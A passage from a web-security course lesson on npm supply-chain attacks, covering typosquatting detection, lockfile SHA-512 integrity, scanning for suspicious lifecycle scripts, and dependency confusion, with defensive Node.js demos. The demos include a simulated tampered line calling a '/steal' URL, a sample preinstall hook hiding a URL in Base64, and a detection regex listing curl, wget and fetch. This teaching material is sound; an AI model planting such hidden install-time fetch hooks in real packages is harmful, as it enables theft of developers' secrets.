<li><strong>Homoglyphs (visually lookalike characters):</strong> replacing a letter with a character that looks nearly identical — such as digit <code>1</code> for lowercase <code>l</code> (<code>1odash</code>), digit <code>0</code> for letter <code>o</code>, or lookalike Unicode letters (for example Cyrillic characters mimicking Latin).</li>
<li><strong>Combosquatting:</strong> appending or prepending plausible words or suffixes such as <code>-js</code>, <code>-utils</code>, <code>-node</code>, or <code>-sdk</code> to a famous library name (for instance <code>lodash-utils</code> or <code>express-js</code>).</li>
<li><strong>Starjacking (repository spoofing):</strong> anyone publishing to npm can type any URL into the <code>"repository"</code> field of <code>package.json</code>. A fake package can point its npm page to the real library’s GitHub repo so the star count looks trustworthy at first glance. Always verify the reverse link: does the official GitHub repo’s README list that exact npm package name?</li>
<li><strong>Slopsquatting (AI hallucination squatting):</strong> when developers ask AI chatbots for code, models sometimes invent plausible-sounding package names that do not exist yet. Attackers monitor common hallucinated names and register them on npm or PyPI with malicious code, waiting for someone to blindly copy-paste <code>npm install</code>.</li>
</ul>

<p>You can write a tiny local guard script in pure Node.js to flag suspicious names in a project before installing. Below we compute the <strong>Levenshtein edit distance</strong> (the minimum number of single-character insertions, deletions, or substitutions needed to turn string <code>a</code> into string <code>b</code>) and also normalize hyphens, underscores, <code>1</code>→<code>l</code>, and <code>0</code>→<code>o</code>. Quick syntax note: <code>Array.from({ length: m + 1 }, () =&gt; Array(n + 1).fill(0))</code> creates a 2D table of <code>m + 1</code> rows and <code>n + 1</code> columns filled with zeros — using a callback ensures each row is a separate array instead of sharing one reference.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/02-typosquat-check.mjs</span>
const POPULAR_PACKAGES = [
  'express', 'cross-env', 'lodash', 'axios', 'jsonwebtoken',
  'bcrypt', 'prisma', 'zod', 'dotenv', 'helmet',
];

function levenshtein(a, b) {
  const m = a.length, n = b.length;
  const dp = Array.from({ length: m + 1 }, () =&gt; Array(n + 1).fill(0));
  for (let i = 0; i &lt;= m; i++) dp[i][0] = i;
  for (let j = 0; j &lt;= n; j++) dp[0][j] = j;
  for (let i = 1; i &lt;= m; i++) {
    for (let j = 1; j &lt;= n; j++) {
      const cost = a[i - 1] === b[j - 1] ? 0 : 1;
      dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + cost);
    }
  }
  return dp[m][n];
}

function normalizeLookalike(name) {
  return name.toLowerCase().replace(/[-_]/g, '').replace(/1/g, 'l').replace(/0/g, 'o');
}

function inspectPackageName(candidate) {
  if (POPULAR_PACKAGES.includes(candidate)) {
    return { status: 'OK', target: candidate, distance: 0, reason: 'Khớp chính xác gói phổ biến' };
  }
  const normCand = normalizeLookalike(candidate);
  for (const legit of POPULAR_PACKAGES) {
    const dist = levenshtein(candidate.toLowerCase(), legit);
    const normDist = levenshtein(normCand, normalizeLookalike(legit));
    if (normDist === 0) {
      return { status: 'CANH BAO', target: legit, distance: dist, reason: 'Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau' };
    }
    if (dist &lt;= 2) {
      return { status: 'CANH BAO', target: legit, distance: dist, reason: &#96;Chỉ lệch &#36;{dist} ký tự so với "&#36;{legit}"&#96; };
    }
  }
  return { status: 'KIEM TRA THU CONG', target: '-', distance: '-', reason: 'Chưa có trong danh sách phổ biến — cần xem npm/GitHub' };
}

const sampleDeps = ['express', 'crossenv', '1odash', 'axois', 'jsonwebtokens', 'helmet', 'my-team-helper'];
console.log('Gói cần cài      | Trạng thái        | Gần với      | Ghi chú');
console.log('-----------------+-------------------+--------------+---------------------------------------------------');
for (const name of sampleDeps) {
  const { status, target, reason } = inspectPackageName(name);
  console.log([name.padEnd(16), status.padEnd(17), target.padEnd(12), reason].join(' | '));
}</code></pre>

<p>Run <code>node chay/sec-8-2-goi-doc/02-typosquat-check.mjs</code>:</p>
<div class="out">Gói cần cài      | Trạng thái        | Gần với      | Ghi chú
-----------------+-------------------+--------------+---------------------------------------------------
express          | OK                | express      | Khớp chính xác gói phổ biến
crossenv         | CANH BAO          | cross-env    | Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau
1odash           | CANH BAO          | lodash       | Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau
axois            | CANH BAO          | axios        | Chỉ lệch 2 ký tự so với "axios"
jsonwebtokens    | CANH BAO          | jsonwebtoken | Chỉ lệch 1 ký tự so với "jsonwebtoken"
helmet           | OK                | helmet       | Khớp chính xác gói phổ biến
my-team-helper   | KIEM TRA THU CONG | -            | Chưa có trong danh sách phổ biến — cần xem npm/GitHub</div>

<p>Keep in mind that this script is an <strong>illustrative toy</strong> comparing against only 10 hardcoded names. A fixed threshold of <code>dist &lt;= 2</code> will produce false positives on legitimate libraries with nearby names (for example <code>bcryptjs</code> vs <code>bcrypt</code>), and triggers even more false alarms on very short names like <code>zod</code> (3 characters). In real workflows, you load a reference list from the top npm packages (or your organisation’s approved list), and treat a <code>CANH BAO</code> flag strictly as a prompt to <strong>verify manually on npm and GitHub</strong> — never as automatic proof that a package is malicious.</p>

<h3>5. Pinning versions, lockfiles, and SHA-512 integrity hashes</h3>
<p>Suppose you typed the exact right package name — say <code>ua-parser-js</code> — six months ago. Why could your production Docker build still get infected overnight? Look at your <code>package.json</code>: by default, <code>npm install</code> writes a <strong>caret range</strong> such as <code>"^0.7.28"</code> or <code>"^1.2.3"</code>. Under Semantic Versioning (<code>major.minor.patch</code>), <code>^1.2.3</code> permits any newer <code>minor</code> or <code>patch</code> release below <code>2.0.0</code>, and <code>^0.7.28</code> permits newer patches in <code>0.7.x</code> — including a freshly hijacked <code>0.7.29</code>!</p>
<p><strong>What if you simply remove <code>^</code> from every line in <code>package.json</code> and stop committing <code>package-lock.json</code>?</strong> That is still not enough for two reasons:</p>
<ol>
<li><strong>Transitive dependencies:</strong> Even if your <code>package.json</code> pins <code>"express": "4.21.2"</code>, Express depends on dozens of sub-packages whose own <code>package.json</code> files use <code>^</code> or <code>~</code> ranges. Without a lockfile, a fresh <code>npm install</code> still resolves the newest matching sub-package from the registry.</li>
<li><strong>Content integrity:</strong> A version string alone says <em>what label</em> you want, not <em>what bytes</em> are inside the tarball. <code>package-lock.json</code> records a cryptographic fingerprint — a Subresource Integrity (SRI) <code>sha512-...</code> hash in the <code>"integrity"</code> field — for every single package in the tree. Like a wax seal with a fingerprint on a shipping box, if even one byte inside the tarball changes, npm refuses to unpack it with an <code>EINTEGRITY</code> error.</li>
</ol>
<p>The second half of the rule is the command you run in CI, Dockerfiles, and teammate setups: use <strong><code>npm ci</code></strong> (Clean Install), never <code>npm install</code>. <code>npm ci</code> deletes <code>node_modules</code>, installs the <em>exact</em> versions and verifies the <em>exact</em> SHA-512 hashes listed in <code>package-lock.json</code>, never edits your lockfile, and fails immediately if <code>package.json</code> and <code>package-lock.json</code> are out of sync.</p>

<p>Let us reproduce both mechanisms in Node using the built-in <code>node:crypto</code> module. <strong>Note that this script is a simulation:</strong> it hashes a plain UTF-8 string to demonstrate the exact <code>sha512-...</code> Subresource Integrity format (<code>crypto.createHash('sha512').update(content, 'utf8').digest('base64')</code>), whereas real <code>npm</code> hashes the raw binary bytes of the downloaded <code>.tgz</code> archive:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</span>
import crypto from 'node:crypto';

function sriSha512(content) {
  const hash = crypto.createHash('sha512').update(content, 'utf8').digest('base64');
  return &#96;sha512-&#36;{hash}&#96;;
}

const cleanTarball = 'export function formatDate(d) { return d.toISOString().slice(0, 10); }&#92;n';
const lockfileEntry = {
  version: '1.2.3',
  resolved: 'https://registry.npmjs.org/tiny-date/-/tiny-date-1.2.3.tgz',
  integrity: sriSha512(cleanTarball),
};

function verifyIntegrity(tarballContent, lockedEntry) {
  const actual = sriSha512(tarballContent);
  return actual === lockedEntry.integrity
    ? { ok: true, actual }
    : { ok: false, actual, expected: lockedEntry.integrity };
}

<span class="tok-comment">// Simulate tampering: same version 1.2.3, one hidden line appended</span>
const tamperedTarball = cleanTarball + '/* hidden */ fetch("http://127.0.0.1:18521/steal");&#92;n';

const available = ['1.2.3', '1.2.4', '1.2.9'];
// Numeric major.minor.patch only, for this local exercise.
const parts = version =&gt; version.split('.').map(Number);
const compare = (a, b) =&gt; {
  const x = parts(a), y = parts(b);
  return x[0] - y[0] || x[1] - y[1] || x[2] - y[2];
};
const latest = available.filter(v =&gt; compare(v, '1.2.3') &gt;= 0 &amp;&amp; compare(v, '2.0.0') &lt; 0)
  .sort(compare).at(-1);
console.log('=== PHẦN 1: Rủi ro của dấu ^ khi không dùng npm ci ===');
console.log('package.json khai báo: "tiny-date": "^1.2.3"');
console.log('Các bản đang có trên registry:', available.join(', '));
console.log('Bản cao nhất khớp "^1.2.3":', latest);
console.log('&#92;n=== PHẦN 2: Kiểm tra dấu vân tay SHA-512 trong package-lock.json ===');
console.log('Lockfile ghim: tiny-date@' + lockfileEntry.version);
const preview = hash =&gt; hash.slice(0, 39) + '...';
console.log('Integrity ghim:', preview(lockfileEntry.integrity));
const clean = verifyIntegrity(cleanTarball, lockfileEntry);
const changed = verifyIntegrity(tamperedTarball, lockfileEntry);
console.log('[Lần 1 - Gói sạch]   Khớp integrity?', clean.ok ? 'DAT (cho phép cài)' : 'CHẶN');
console.log('[Lần 2 - Gói bị sửa] Khớp integrity?', changed.ok ? 'DAT' : 'CHẶN (EINTEGRITY - sai mã băm SHA-512!)');
if (!changed.ok) {
  console.log('  Mong đợi:', preview(changed.expected));
  console.log('  Thực tế :', preview(changed.actual));
}</code></pre>

<p>Run <code>node chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</code>:</p>
<div class="out">=== PHẦN 1: Rủi ro của dấu ^ khi không dùng npm ci ===
package.json khai báo: "tiny-date": "^1.2.3"
Các bản đang có trên registry: 1.2.3, 1.2.4, 1.2.9
Bản cao nhất khớp "^1.2.3": 1.2.9

=== PHẦN 2: Kiểm tra dấu vân tay SHA-512 trong package-lock.json ===
Lockfile ghim: tiny-date@1.2.3
Integrity ghim: sha512-XtFXXI47iHUfb2IrC60HZIB++uqgh3ew...
[Lần 1 - Gói sạch]   Khớp integrity? DAT (cho phép cài)
[Lần 2 - Gói bị sửa] Khớp integrity? CHẶN (EINTEGRITY - sai mã băm SHA-512!)
  Mong đợi: sha512-XtFXXI47iHUfb2IrC60HZIB++uqgh3ew...
  Thực tế : sha512-svR3VUZjtlKbw71TM4dOdV5MZxTfDay7...</div>

<p>To verify a <strong>real <code>.tgz</code> tarball</strong> the same way npm does, pack a local package with <code>npm pack</code> and compute its SHA-512 hash over the actual archive bytes (not executed here):</p>

<pre><code class="language-bash"><span class="tok-comment"># Real npm comparison: inspect the integrity hash computed over actual .tgz bytes</span>
npm pack --json
shasum -a 512 tiny-date-1.2.3.tgz
<span class="tok-comment"># Base64 SRI string matching the "integrity" field in package-lock.json:</span>
openssl dgst -sha512 -binary tiny-date-1.2.3.tgz | openssl base64 -A</code></pre>

<p>Now put <code>ignore-scripts</code>, exact saving, and <code>npm ci</code> together in your project configuration (these config snippets are for your real projects and are not executed here; they enforce the safeguards demonstrated in Demos 1 and 3). <strong>What is the trade-off when you disable lifecycle scripts globally?</strong> Legitimate packages that rely on install hooks — such as <code>sharp</code>, native C/C++ modules (<code>bcrypt</code>, <code>better-sqlite3</code>), <code>esbuild</code>, or Git-hook tools like <code>husky</code> — will skip their build/setup steps and fail until you explicitly approve them. The safe industry workflow is an <strong>allowlist approach</strong>: install everything with scripts disabled first, then run <code>npm rebuild &lt;pkg&gt;</code> (or an explicit tool command like <code>npx prisma generate</code>) <em>only</em> for vetted packages you intentionally trust. If you use <strong>pnpm</strong>, it even supports a built-in allowlist via <code>onlyBuiltDependencies</code> (configured with <code>pnpm approve-builds</code>), and starting with <strong>pnpm v10</strong>, dependency install scripts are blocked by default:</p>

<pre><code class="language-bash"><span class="tok-comment"># .npmrc (commit inside your repo, or place ignore-scripts=true in ~/.npmrc on your laptop)</span>
ignore-scripts=true
save-exact=true

<span class="tok-comment"># In Dockerfile and CI/CD pipelines (never run plain "npm install" there)</span>
npm ci --ignore-scripts

<span class="tok-comment"># Allowlist workflow: rebuild ONLY vetted packages that genuinely need native/build steps,</span>
<span class="tok-comment"># or invoke their explicit CLI commands after reviewing them:</span>
npm rebuild sharp esbuild
npx prisma generate</code></pre>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Before install</span><span class="lz-v">Verify exact package name, weekly downloads, official GitHub link, maintainer history, and <code>npm provenance</code> before adding anything.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Install time</span><span class="lz-v">Set <code>ignore-scripts=true</code> in <code>.npmrc</code> and run <code>npm ci --ignore-scripts</code> so <code>preinstall</code>/<code>postinstall</code> never auto-execute.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Reproducible tree</span><span class="lz-v">Commit <code>package-lock.json</code> (with <code>integrity</code> SHA-512 hashes) and save exact versions (<code>save-exact=true</code>) to block silent upgrades.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Blast-radius limit</span><span class="lz-v">Keep production secrets out of build/install steps and restrict outbound network access in CI containers so a rogue script has nothing to steal or phone home to.</span></div>
</div>

<h3>6. Detecting malicious packages and auditing lifecycle scripts</h3>
<p>How do you spot a suspicious package <em>before</em> an official CVE exists? Remember: <code>npm audit</code> only checks known advisories. A malicious package published 20 minutes ago will show <code>0 vulnerabilities</code> in <code>npm audit</code>! Security-conscious developers combine two checks:</p>
<ol>
<li><strong>Manual / local inspection:</strong> before allowing a package to run scripts, scan <code>node_modules/</code> to see <em>which</em> packages actually define <code>preinstall</code>, <code>install</code>, <code>postinstall</code>, or <code>prepare</code> hooks (note that <code>prepare</code> almost only runs when installing a package directly from a Git repository rather than a standard npm tarball, though it is still worth checking). Most pure-JavaScript utility libraries (date formatters, string helpers, validators) have zero reason to run an install script. If a tiny color or string helper has a <code>preinstall</code> calling <code>curl</code>, <code>fetch</code>, <code>eval</code>, or <code>atob</code> (Base64 decoding to hide a URL), stop immediately.</li>
<li><strong>Automated behavioural tools:</strong> tools like <strong>Socket</strong> (<code>socket.dev</code>) analyse package <em>behaviour</em> — whether a new version suddenly adds network calls, reads <code>process.env</code>, adds an install script, or contains obfuscated code — catching supply-chain attacks before any CVE is filed. Also look for the <strong>npm provenance</strong> badge on npmjs.com, which cryptographically links a published package to a specific source repository and CI build workflow. Keep its limits clear, though: provenance does <em>not</em> prove a package is clean — if the repository or CI workflow itself is compromised, a malicious release will still carry valid provenance, and conversely a legitimate package without provenance is not necessarily malicious. (For automated dependency updates and SBOM generation, see <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>; for full criteria to judge whether you should add a package at all, see <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Lesson 8.4</a>.)</li>
</ol>

<p>The self-contained script below builds a mini <code>node_modules/</code> in a temp folder and scans every package (including scoped <code>@org/name</code> directories) for lifecycle hooks, highlighting commands that contain network or obfuscation patterns:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const LIFECYCLE_HOOKS = ['preinstall', 'install', 'postinstall', 'prepare'];

<span class="tok-comment">// Build a sample node_modules tree in a temp directory (normal, legitimate build, and suspicious packages)</span>
const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-2-scan-'));
const nm = path.join(tmpRoot, 'node_modules');

const samplePackages = [
  { name: 'express', version: '4.21.2', scripts: { test: 'mocha' } },
  { name: 'esbuild', version: '0.24.0', scripts: { postinstall: 'node install.js' } },
  { name: 'tiny-color-helper', version: '1.0.2', scripts: { preinstall: 'node -e "fetch(atob(&#92;'aHR0cDovLzEyNy4wLjAuMTo5OTk5&#92;'))"' } },
  { name: '@scope/clean-utils', version: '2.1.0', scripts: { build: 'tsc' } },
];

for (const pkg of samplePackages) {
  const dir = path.join(nm, pkg.name);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2));
}

function scanNodeModules(nodeModulesDir) {
  const findings = [];
  for (const entry of fs.readdirSync(nodeModulesDir)) {
    const full = path.join(nodeModulesDir, entry);
    const dirs = entry.startsWith('@')
      ? fs.readdirSync(full).map((sub) =&gt; path.join(full, sub))
      : [full];

    for (const pkgDir of dirs) {
      const manifestPath = path.join(pkgDir, 'package.json');
      if (!fs.existsSync(manifestPath)) continue;
      const manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
      const scripts = manifest.scripts ?? {};
      for (const hook of LIFECYCLE_HOOKS) {
        if (scripts[hook]) {
          const suspicious = /curl|wget|powershell|atob|eval|http|fetch/i.test(scripts[hook]);
          findings.push({
            pkg: &#96;&#36;{manifest.name}@&#36;{manifest.version}&#96;,
            hook,
            cmd: scripts[hook],
            level: suspicious ? 'CAO (đáng ngờ)' : 'KIỂM TRA (có thể hợp lệ)',
          });
        }
      }
    }
  }
  return findings;
}

try {
  const results = scanNodeModules(nm);
  console.log(&#96;Đã quét &#36;{samplePackages.length} gói trong node_modules -&gt; phát hiện &#36;{results.length} lifecycle script:&#92;n&#96;);
  for (const r of results) {
    console.log(&#96;- [&#36;{r.level}] &#36;{r.pkg} (&#36;{r.hook}): &#36;{r.cmd}&#96;);
  }
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

<p>Run <code>node chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</code>:</p>
<div class="out">Đã quét 4 gói trong node_modules -&gt; phát hiện 2 lifecycle script:

- [KIỂM TRA (có thể hợp lệ)] esbuild@0.24.0 (postinstall): node install.js
- [CAO (đáng ngờ)] tiny-color-helper@1.0.2 (preinstall): node -e "fetch(atob('aHR0cDovLzEyNy4wLjAuMTo5OTk5'))"</div>

<p>Look at the contrast: <code>esbuild</code> uses a known binary installer script that you can verify, whereas <code>tiny-color-helper</code> hides a URL inside Base64 (<code>atob(...)</code>) inside a <code>preinstall</code> hook — a giant red flag. <strong>Important limitation:</strong> that regex (<code>curl|wget|powershell|atob|eval|http|fetch</code>) is only a basic heuristic, <em>not</em> a reliable malware detector. Attackers easily evade keyword matching by setting <code>"postinstall": "node scripts/setup.js"</code> (which looks just as innocent as <code>node install.js</code>) and hiding obfuscated code, split strings, or Node’s built-in <code>http</code>/<code>https</code> calls inside that separate <code>.js</code> file. Treat every <code>[KIỂM TRA]</code> result as a reminder to actually open and read the target script before approving it.</p>

<h3>7. What works vs common false fixes</h3>
<p>Many teams believe they are protected because they follow half a best practice. Keep this comparison table handy during code reviews:</p>
<table>
<thead><tr><th>Common belief (NOT enough)</th><th>Why it fails</th><th>What actually works</th></tr></thead>
<tbody>
<tr><td>“<code>npm audit</code> says 0 vulnerabilities, so our packages are safe.”</td><td><code>npm audit</code> only flags known, reported CVEs/advisories. Brand-new malicious or typosquatted packages are not in the database yet.</td><td>Combine <code>npm audit</code> with name verification, <code>ignore-scripts=true</code>, lockfile reviews, and behavioural scanners (like Socket).</td></tr>
<tr><td>“I removed <code>^</code> from <code>package.json</code>, so we do not need <code>package-lock.json</code>.”</td><td>Transitive dependencies still specify <code>^</code> ranges internally, and <code>package.json</code> has no SHA-512 <code>integrity</code> hashes.</td><td>Commit <code>package-lock.json</code> and enforce <code>npm ci</code> in CI, Docker, and onboarding docs.</td></tr>
<tr><td>“Setting <code>ignore-scripts=true</code> stops every malicious package.”</td><td>It blocks install-time hooks (like <code>crossenv</code> and <code>ua-parser-js</code>), but cannot stop malicious code executed at runtime when you <code>import</code> the library (like <code>flatmap-stream</code>).</td><td>Treat <code>ignore-scripts=true</code> as one layer alongside strict vetting, minimal dependencies, and runtime least privilege.</td></tr>
<tr><td>“I read the source code on GitHub and it looked clean.”</td><td>The <code>.tgz</code> archive published to npm does not have to match GitHub — attackers can add minified malware right before <code>npm publish</code>.</td><td>Inspect the actual unpacked tarball in <code>node_modules/</code> (or via <code>npm pack</code>) and review lockfile/code diffs; treat <code>npm provenance</code> as an additional signal, not a replacement for diff review.</td></tr>
<tr><td>“I ran <code>npm uninstall</code> right away, so nothing leaked.”</td><td>If lifecycle scripts ran, secrets in <code>process.env</code> or local dotfiles may already have been exfiltrated during install.</td><td>Assume compromise: rotate all API keys, DB credentials, SSH keys, and npm/cloud tokens accessible to that user or CI runner.</td></tr>
</tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — trusting the GitHub repo as proof of what is inside the npm package.</strong> Remember the 2018 <code>event-stream</code> / <code>flatmap-stream</code> attack: the code visible on GitHub was clean, while <code>flatmap-stream@0.1.1</code> uploaded to npm contained the encrypted wallet stealer. Treat <code>npm provenance</code> as a helpful additional signal (when available), and inspect the actual published tarball/diff rather than assuming GitHub equals npm.</p></div>

<h3>8. Advanced variant: Dependency Confusion &amp; the Spring Boot side</h3>
<p>In February 2021, security researcher <strong>Alex Birsan</strong> demonstrated <strong>Dependency Confusion</strong> against major tech companies (including Apple, Microsoft, PayPal, Shopify, and Tesla). Here is how it works: suppose your company builds an internal package named <code>fpt-internal-auth</code> hosted on a private registry at version <code>1.2.0</code>, and that name is never registered on public npm. If the package name leaks (in a public frontend bundle or a config snippet), an attacker registers <code>fpt-internal-auth</code> on <em>public</em> npm with version <code>99.0.0</code> and a malicious <code>preinstall</code> script. When a merged proxy/virtual registry aggregates both internal and public sources, or when an unscoped package name resolves against public npm by default, the higher version wins (<code>99.0.0 &gt; 1.2.0</code>) — pulling the attacker’s public package instead of your private one!</p>
<p><strong>How to defend against Dependency Confusion in npm:</strong> always namespace internal packages under an organisation scope (such as <code>@my-company/internal-auth</code>), reserve that scope on public npm so nobody else can claim it, and route that scope explicitly in <code>.npmrc</code>:</p>
<pre><code class="language-bash"><span class="tok-comment"># .npmrc — route @my-company packages ONLY to the private registry (not executed here)</span>
@my-company:registry=https://npm.internal.example.com/
ignore-scripts=true</code></pre>

<p><strong>On the Spring Boot / Java side:</strong> how does the Java ecosystem compare? Standard Maven/Gradle JAR dependencies do <em>not</em> have an npm-style <code>postinstall</code> hook that runs automatically on download, and Maven Central enforces reverse-domain <code>groupId</code> ownership (such as <code>org.springframework.boot</code>), which makes casual typosquatting harder than flat npm names. <strong>However, Java projects are NOT immune:</strong> (1) a developer can still mistype a <code>groupId</code> or <code>artifactId</code>; (2) Maven plugins and Gradle build scripts (<code>build.gradle</code>) execute arbitrary JVM code during build time; and (3) version ranges like <code>[1.0,2.0)</code> or unpinned <code>SNAPSHOT</code> builds can silently pull modified artifacts.</p>
<p>In Spring Boot, always declare exact dependency versions (often managed cleanly via Spring Boot’s parent BOM in <code>pom.xml</code>) and avoid version ranges. In Gradle, you can lock cryptographic SHA-256 checksums for every JAR and plugin — the exact Java equivalent of npm’s <code>integrity</code> hashes — using <code>./gradlew --write-verification-metadata sha256</code>, which generates <code>gradle/verification-metadata.xml</code>. Once this file is present in your repository, Gradle enforces strict SHA-256 verification automatically (illustrative snippet below, not executed here):</p>

<pre><code class="language-html">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
<span class="tok-comment">&lt;!-- gradle/verification-metadata.xml (when this file is present, Gradle enforces STRICT SHA-256 verification) --&gt;</span>
&lt;verification-metadata xmlns="https://schema.gradle.org/dependency-verification"&gt;
  &lt;configuration&gt;
    &lt;verify-metadata&gt;true&lt;/verify-metadata&gt;
  &lt;/configuration&gt;
  &lt;components&gt;
    &lt;component group="org.example" name="safe-helper" version="1.2.3"&gt;
      &lt;artifact name="safe-helper-1.2.3.jar"&gt;
        &lt;sha256 value="5e87d84077de0c60d9ff4eedbc9fac1506693019eb6f55652afc9e1ff235bd15"
                reason="Verified against official release"/&gt;
      &lt;/artifact&gt;
    &lt;/component&gt;
  &lt;/components&gt;
&lt;/verification-metadata&gt;</code></pre>

<h3>How teams handle this at work</h3>
<p>In production engineering teams (including enterprise outsourcing companies and DevSecOps pipelines — see <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> and <a href="/courses/github-actions">GitHub Actions</a>), protecting the dependency supply chain is a team habit, not a one-time setting:</p>
<ul>
<li><strong>PR review rule for lockfiles:</strong> any pull request that modifies <code>package.json</code> or <code>package-lock.json</code> triggers a quick check: was a new package actually needed? Does the <code>resolved</code> URL point to the expected registry? Did a minor update suddenly introduce an install script?</li>
<li><strong>Frozen, script-free CI installs:</strong> Dockerfiles and CI jobs run <code>npm ci --ignore-scripts</code>. If native compilation is genuinely required (for instance <code>sharp</code> or <code>prisma</code>), only that vetted step is executed explicitly, with no production secrets injected into the install stage.</li>
<li><strong>Private registry proxy with cooldown:</strong> larger organisations proxy npm and Maven Central through Artifactory, Nexus, or Verdaccio, optionally blocking packages published within the last few days (cooldown window) so newly hijacked releases like <code>ua-parser-js@0.7.29</code> get caught by the community before any developer can download them.</li>
<li><strong>Secret isolation:</strong> developers avoid keeping production database passwords or cloud admin keys in everyday shell environment variables, limiting what a rogue script could ever grab.</li>
<li><strong>Publisher &amp; maintainer account hardening:</strong> teams that publish internal or open-source packages enforce phishing-resistant 2FA (hardware security keys / WebAuthn, not just phishable TOTP) on npm and GitHub accounts, replace classic long-lived tokens with short-lived granular tokens or tokenless <strong>Trusted Publishing (OIDC)</strong>, and publish exclusively from CI/CD pipelines so releases carry <code>npm provenance</code> — directly closing the account-takeover root cause behind <code>ua-parser-js</code>, <code>chalk</code>/<code>debug</code>, and Shai-Hulud.</li>
</ul>

<h3>What interviewers will ask</h3>
<ul>
<li><strong>Question 1: What is the security difference between <code>npm install</code> and <code>npm ci</code>?</strong><br>
<em>Short answer:</em> <code>npm install</code> can resolve newer versions within <code>^</code>/<code>~</code> ranges and rewrite <code>package-lock.json</code>, which risks pulling a freshly hijacked patch release. <code>npm ci</code> deletes <code>node_modules</code>, installs strictly from <code>package-lock.json</code>, verifies every package’s SHA-512 <code>integrity</code> hash, and fails immediately if <code>package.json</code> and the lockfile disagree.</li>
<li><strong>Question 2: You discover a dependency your CI installed 10 minutes ago had a compromised version with a malicious <code>preinstall</code> script. What do you do step by step?</strong><br>
<em>Short answer:</em> (1) Stop deployments and pin/downgrade to a verified clean version; (2) assume every secret accessible to that CI runner or developer machine (env vars, API keys, DB passwords, npm/GitHub/cloud tokens) was exfiltrated and rotate all of them immediately; (3) audit logs for unauthorised access using the old credentials; (4) harden CI with <code>npm ci --ignore-scripts</code> and secret isolation so it cannot repeat.</li>
<li><strong>Question 3: What is Dependency Confusion and how do you prevent it?</strong><br>
<em>Short answer:</em> It happens when an internal private package name is unclaimed on public npm; an attacker publishes the same name publicly with a higher version (e.g. <code>99.0.0</code>) so misconfigured package managers pull the public malicious copy. You prevent it by using scoped names (<code>@company/pkg</code>), reserving the scope publicly, mapping that scope explicitly to your private registry in <code>.npmrc</code>, and committing lockfiles.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</code> on your machine and observe Round 1 leaking all three fake secrets vs Round 2 blocking them with <code>ignore-scripts=true</code>.</li>
<li>Open <code>chay/sec-8-2-goi-doc/02-typosquat-check.mjs</code>, add three dependencies from one of your own Node.js projects (plus one deliberate typo of each) to <code>sampleDeps</code>, and run it to confirm the detector flags your typos.</li>
<li>Run <code>node chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</code> and then modify one character in <code>cleanTarball</code> to watch the SHA-512 <code>integrity</code> hash change completely.</li>
<li>Run <code>node chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</code>. Then inspect one of your own projects (without installing anything new): check whether <code>package-lock.json</code> is committed in Git and add <code>ignore-scripts=true</code> to a test <code>.npmrc</code>.</li>
</ol>
<p><strong>Done when:</strong> All four scripts run cleanly with zero errors; you see <code>0</code> leaked records in Round 2 of Demo 1, <code>CANH BAO</code> on your added typos in Demo 2, <code>EINTEGRITY</code> on tampered bytes in Demo 3, and <code>CAO (đáng ngờ)</code> on the obfuscated <code>preinstall</code> in Demo 4.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Typosquatting</span><span class="v">Publishing a malicious package under a name very close to a popular library to catch typing mistakes.</span></div>
<div class="kv"><span class="k">Slopsquatting</span><span class="v">Registering package names that AI coding tools frequently hallucinate so copy-pasting installs malware.</span></div>
<div class="kv"><span class="k">Lifecycle script</span><span class="v">Hooks in <code>package.json</code> (<code>preinstall</code>, <code>install</code>, <code>postinstall</code>) that npm runs automatically during installation.</span></div>
<div class="kv"><span class="k">Lockfile (<code>package-lock.json</code>)</span><span class="v">File recording exact resolved versions, registry URLs, and SHA-512 integrity hashes for the entire dependency tree.</span></div>
<div class="kv"><span class="k">SRI Integrity hash</span><span class="v">Cryptographic checksum (such as <code>sha512-...</code>) verifying that downloaded tarball bytes match what was locked.</span></div>
<div class="kv"><span class="k">Dependency confusion</span><span class="v">Attack where a higher-version public package hijacks an unclaimed private internal package name.</span></div>
<div class="kv"><span class="k">npm provenance</span><span class="v">Cryptographic attestation linking an npm package to a specific source repository and CI workflow — an additional trust signal, not proof that the code is clean.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Malicious packages are deliberate supply-chain attacks (<strong>A03:2025</strong>) — unlike accidental bugs in Lesson 8.1, brand-new malware is often invisible to <code>npm audit</code>.</li>
<li><code>preinstall</code> and <code>postinstall</code> scripts execute <em>during installation</em> before you ever import the package, allowing immediate theft of <code>process.env</code> secrets and tokens (as in <code>crossenv</code> 2017, <code>ua-parser-js</code> 2021, and the Shai-Hulud worm in September 2025).</li>
